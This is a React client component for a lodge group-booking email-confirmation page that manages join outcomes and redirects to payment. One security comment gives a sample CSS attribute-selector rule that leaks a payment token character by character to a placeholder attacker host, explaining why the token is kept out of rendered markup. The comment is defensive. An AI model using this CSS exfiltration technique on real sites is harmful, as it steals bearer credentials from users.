"use client";

import { useEffect, useRef, useState } from "react";
import { AlertTriangle, CheckCircle2, Clock, type LucideIcon } from "lucide-react";
import { Button } from "@/components/ui/button";
import { Card, CardContent, CardHeader, CardTitle } from "@/components/ui/card";
import type { ClubIdentity } from "@/config/club-identity-types";
import {
  formatStayDateOrNull,
} from "@/lib/club-time";
import { cn, formatCents } from "@/lib/utils";
import { scrollToError } from "@/hooks/use-scroll-to-feedback";
import { useClubFormat } from "@/components/club-format-provider";
import { NoAdultDates } from "@/components/group-booking/no-adult-dates";
import { groupJoinStandingOf, type GroupJoinStanding } from "@/lib/group-join-standing";

type Outcome =
  | "idle"
  | "submitting"
  | "created"
  // The link has been used: where that booking has got to (`INV-HOST-060`).
  | { standing: GroupJoinStanding }
  | "invalid"
  | "expired"
  | "not_joinable"
  | "capacity_full"
  // #2363: the lodge's minimum-stay rules no longer allow this group's dates.
  | "minimum_stay"
  // #2569: the lodge requires an adult member to cover non-member guests, and
  // this sign-up has nobody on it who can.
  | "adult_member_hosting"
  | "error";

interface CreatedDetails {
  payToken?: string;
  priceCents?: number;
  checkIn?: string;
  checkOut?: string;
  guestCount?: number;
}

/** What a used link says: an officer decides first, there is a payment to make, it is paid, or it has ended. */
function UsedLinkScreen({
  standing,
  clubName,
  takesFocus,
}: {
  standing: GroupJoinStanding;
  clubName: string;
  /** It replaces the button just pressed, so it takes the focus that button had. */
  takesFocus: boolean;
}) {
  const screen = useRef<HTMLDivElement>(null);
  useEffect(() => {
    if (takesFocus) scrollToError(screen, { block: "center" });
  }, [takesFocus]);
  const says = USED_LINK_SCREENS[standing];
  const detail = says.detail?.(clubName);
  return (
    <div ref={screen} tabIndex={-1} className="space-y-2 outline-none">
      <div className={cn("flex items-start gap-2", says.tone)}>
        <says.icon className="h-6 w-6 shrink-0" aria-hidden />
        <p className="font-medium">{says.heading}</p>
      </div>
      {detail ? <p className="text-sm text-muted-foreground">{detail}</p> : null}
    </div>
  );
}

const USED_LINK_SCREENS: Record<
  GroupJoinStanding,
  { icon: LucideIcon; tone: string; heading: string; detail?: (clubName: string) => string }
> = {
  waiting: {
    icon: Clock,
    tone: "text-info-11",
    heading: "Your email is confirmed. Your booking is waiting for a Booking Officer.",
    detail: () =>
      "A child in your party has no adult staying on some nights, so an officer needs to look at your booking. There is nothing to pay yet. We'll email you when they decide. You can open this link again to see where it has got to.",
  },
  payable: {
    icon: CheckCircle2,
    tone: "text-success-11",
    heading: "Your place is ready to pay for. It is not confirmed until you pay.",
    detail: (clubName) => `Check your email for the payment link. If you can't find it, contact ${clubName}.`,
  },
  paid: { icon: CheckCircle2, tone: "text-success-11", heading: "You're confirmed for this group booking. There is nothing more to pay." },
  ended: {
    icon: AlertTriangle,
    tone: "text-warning-11",
    heading: "This booking is no longer going ahead.",
    detail: (clubName) => `If you think this is a mistake, contact ${clubName} or your group's organiser.`,
  },
};

export function GroupJoinVerifyPageClient({
  club,
  token,
  lodgeName = null,
  noAdultNights = [],
  standing = null,
}: {
  club: ClubIdentity;
  token: string;
  /**
   * The lodge this group is actually staying at (#2919), resolved server-side
   * from the token. Null when the token is unknown or malformed, which reads as
   * the club's default lodge — the same wording the page has always shown, so
   * the copy never becomes a "does this token exist?" oracle.
   */
  lodgeName?: string | null;
  /** Dates a child has no adult, for a live unused link only (`INV-HOST-060`). */
  noAdultNights?: readonly string[];
  /** Where the booking stands when the link was used before this page opened. */
  standing?: GroupJoinStanding | null;
}) {
  const format = useClubFormat();
  const [outcome, setOutcome] = useState<Outcome>(standing ? { standing } : "idle");
  const [details, setDetails] = useState<CreatedDetails>({});
  const [message, setMessage] = useState<string>("");

  /**
   * Hand off to the pay-by-link page.
   *
   * The token is taken as an ARGUMENT and used only inside this function, which
   * runs in the browser and writes nothing into the document. That is the whole
   * security property of #2827: `payToken` is a BEARER CREDENTIAL for
   * `/pay/[token]`, so it may live in component state and in a navigation, but it
   * must never be rendered into markup.
   *
   * This page is public and carries the club's normal chrome, which includes the
   * admin-authored Raw CSS from Site Appearance. CSS attribute selectors read a
   * value one character at a time:
   *
   *     a[href^="/pay/9f3a"] { background: url(https://attacker.example/9f3a); }
   *
   * so the `<a href={`/pay/${payToken}`}>` this replaces turned the recovery link
   * into a payment-token oracle for anyone who can edit the site's styling. A
   * content/styling administrator is deliberately NOT inside the payment-token
   * trust boundary, so the control is to keep the credential out of rendered,
   * selectable page data rather than to take Raw CSS or club styling away.
   */
  function goToPayment(payToken: string) {
    window.location.href = `/pay/${encodeURIComponent(payToken)}`;
  }

  async function confirm() {
    setOutcome("submitting");
    setMessage("");
    try {
      const res = await fetch(
        `/api/group-bookings/join/verify/${encodeURIComponent(token)}`,
        { method: "POST" }
      );
      const data = await res.json().catch(() => ({}));

      if (res.status === 404) return setOutcome("invalid");
      if (res.status === 410) return setOutcome("expired");
      if (res.status === 409) {
        setMessage(data.message || "");
        if (data.outcome === "capacity_full") return setOutcome("capacity_full");
        // #2363: minimum stay is its own 409 outcome — the group's dates no
        // longer satisfy the lodge's rules, which is not the same story as a
        // group that stopped accepting joins.
        if (data.outcome === "minimum_stay") return setOutcome("minimum_stay");
        // #2569: its own outcome for the same reason — "this lodge needs an adult
        // member with you" is a different story from "this group stopped
        // accepting joins", and it tells the joiner who can fix it.
        if (data.outcome === "adult_member_hosting") {
          return setOutcome("adult_member_hosting");
        }
        return setOutcome("not_joinable");
      }
      if (!res.ok) return setOutcome("error");

      if (data.outcome === "already_done") {
        return setOutcome({ standing: groupJoinStandingOf(data.standing) });
      }
      if (data.outcome === "waiting") return setOutcome({ standing: "waiting" });
      if (data.outcome === "created") {
        setDetails({
          payToken: data.payToken,
          priceCents: data.priceCents,
          checkIn: data.checkIn,
          checkOut: data.checkOut,
          guestCount: data.guestCount,
        });
        setOutcome("created");
        // Hand straight off to the existing pay-by-link page.
        if (data.payToken) {
          goToPayment(data.payToken);
        }
        return;
      }
      setOutcome("error");
    } catch {
      setOutcome("error");
    }
  }

  // Read into a const so the recovery control's click handler can close over a
  // NARROWED value. `details.payToken` is optional, and TypeScript does not carry
  // a narrowing on a mutable property into a callback, so the alternative would
  // be a non-null assertion on the very value this issue is about.
  const payToken = details.payToken;

  return (
    <div className="mx-auto flex min-h-[60vh] max-w-lg items-center justify-center p-4">
      <Card className="w-full">
        <CardHeader>
          {/* join/verify/[token]/page.tsx has no h1 of its own — this card is
              the whole page. */}
          <CardTitle headingLevel={1}>Confirm your group booking spot</CardTitle>
        </CardHeader>
        <CardContent className="space-y-4">
          {outcome === "idle" || outcome === "submitting" ? (
            <>
              <p className="text-sm text-muted-foreground">
                {noAdultNights.length > 0 ? "Confirm your email to continue joining the group at" : "Confirm your email to finalise your spot at"}{" "}
                {lodgeName ?? club.lodgeName}.
                {noAdultNights.length > 0
                  ? null
                  : " We'll then take you to a secure page to pay for your stay."}
              </p>
              {noAdultNights.length > 0 ? (
                <NoAdultDates nights={noAdultNights}>
                  You can still confirm your email.
                </NoAdultDates>
              ) : null}
              <Button onClick={confirm} disabled={outcome === "submitting"}>
                {outcome === "submitting"
                  ? "Confirming..."
                  : noAdultNights.length > 0
                    ? "Confirm"
                    : "Confirm and continue to payment"}
              </Button>
            </>
          ) : null}

          {outcome === "created" ? (
            <div className="space-y-3">
              <div className="flex items-center gap-2 text-success-11">
                <CheckCircle2 className="h-6 w-6 shrink-0" />
                <p className="font-medium">Your spot is reserved — taking you to payment...</p>
              </div>
              {details.checkIn && details.checkOut ? (
                <div className="rounded-md border bg-card p-3 text-sm text-muted-foreground">
                  <p>
                    Dates: {formatStayDateOrNull(details.checkIn, format) ?? details.checkIn} to{" "}
                    {formatStayDateOrNull(details.checkOut, format) ?? details.checkOut}
                  </p>
                  {typeof details.guestCount === "number" ? (
                    <p className="mt-1">Guests: {details.guestCount}</p>
                  ) : null}
                  {typeof details.priceCents === "number" ? (
                    <p className="mt-1 font-semibold text-foreground">
                      Amount due: {formatCents(details.priceCents, format)}
                    </p>
                  ) : null}
                </div>
              ) : null}
              {payToken ? (
                <p className="text-sm text-muted-foreground">
                  If you are not redirected,{" "}
                  {/*
                    A button, not a link, and deliberately so (#2827). It looks and
                    reads like the link it replaces, but the destination lives in
                    JavaScript state instead of an `href`, so there is no rendered
                    attribute for admin Raw CSS to select on. See `goToPayment`.

                    No no-JavaScript path is lost by this: reaching this state at
                    all requires the Confirm button's `fetch`, and only that
                    response carries the token.
                  */}
                  <Button
                    type="button"
                    variant="link"
                    className="h-auto p-0 align-baseline text-sm underline"
                    onClick={() => goToPayment(payToken)}
                  >
                    continue to payment
                  </Button>
                  .
                </p>
              ) : null}
            </div>
          ) : null}

          {typeof outcome === "object" ? <UsedLinkScreen standing={outcome.standing} clubName={club.name} takesFocus={standing === null} /> : null}

          {outcome === "expired" ? (
            <div className="space-y-2">
              <div className="flex items-center gap-2 text-warning-11">
                <Clock className="h-6 w-6 shrink-0" />
                <p className="font-medium">This confirmation link has expired.</p>
              </div>
              <p className="text-sm text-muted-foreground">
                Confirmation links are valid for 48 hours. Ask the organiser for a fresh link, or
                submit a new request to join.
              </p>
            </div>
          ) : null}

          {outcome === "capacity_full" ? (
            <div className="flex items-start gap-2 text-warning-11">
              <AlertTriangle className="h-6 w-6 shrink-0" />
              <p className="font-medium">
                The lodge has filled up for these dates, so this spot is no longer available.
              </p>
            </div>
          ) : null}

          {outcome === "minimum_stay" ? (
            <div className="space-y-2">
              <div className="flex items-start gap-2 text-warning-11">
                <AlertTriangle className="h-6 w-6 shrink-0" />
                <p className="font-medium">
                  This group&apos;s stay is shorter than the minimum stay
                  required for those nights, so we can&apos;t confirm your spot.
                </p>
              </div>
              {/*
                No echo of the server's `message` here, unlike the not_joinable
                branch below. This outcome writes its own full copy, and the
                server's sentence for it is deliberately generic (#2363) — it
                would only restate the heading. The detail that WOULD add
                something, the rule and its night count, is intentionally never
                sent to this unauthenticated page.
              */}
              <p className="text-sm text-muted-foreground">
                Please contact the organiser — the rules for these dates changed
                after you asked to join. Nothing has been booked and you
                haven&apos;t been charged.
              </p>
            </div>
          ) : null}

          {outcome === "adult_member_hosting" ? (
            <div className="space-y-2">
              <div className="flex items-start gap-2 text-warning-11">
                <AlertTriangle className="h-6 w-6 shrink-0" />
                <p className="font-medium">
                  This lodge asks that non-member guests are covered by an adult
                  member for every night they stay, so we can&apos;t confirm your
                  spot on its own.
                </p>
              </div>
              {/*
                Its own copy, and no echo of the server's `message`, for the same
                reason the minimum-stay branch above writes its own: the server's
                sentence is deliberately generic on this unauthenticated page
                (#2569 §5), and the detail that would add something — which nights
                are uncovered, and which kinds of adult member the club counts — is
                never sent here.

                The organiser is named as the way out rather than the exception
                door: asking a Booking Officer needs a member account, which a
                non-member joiner does not have.
              */}
              <p className="text-sm text-muted-foreground">
                Please contact the organiser — they can add cover for these
                nights or ask a Booking Officer to approve it. Nothing has been
                booked and you haven&apos;t been charged.
              </p>
            </div>
          ) : null}

          {outcome === "not_joinable" ? (
            <div className="flex items-start gap-2 text-warning-11">
              <AlertTriangle className="h-6 w-6 shrink-0" />
              <p className="font-medium">
                {message || "This group is no longer accepting joins."}
              </p>
            </div>
          ) : null}

          {outcome === "invalid" || outcome === "error" ? (
            <div className="space-y-2">
              <div className="flex items-center gap-2 text-warning-11">
                <AlertTriangle className="h-6 w-6 shrink-0" />
                <p className="font-medium">This confirmation link is not valid.</p>
              </div>
              <p className="text-sm text-muted-foreground">
                Please check you used the most recent link from your email, or contact{" "}
                {club.name} for help.
              </p>
            </div>
          ) : null}
        </CardContent>
      </Card>
    </div>
  );
}
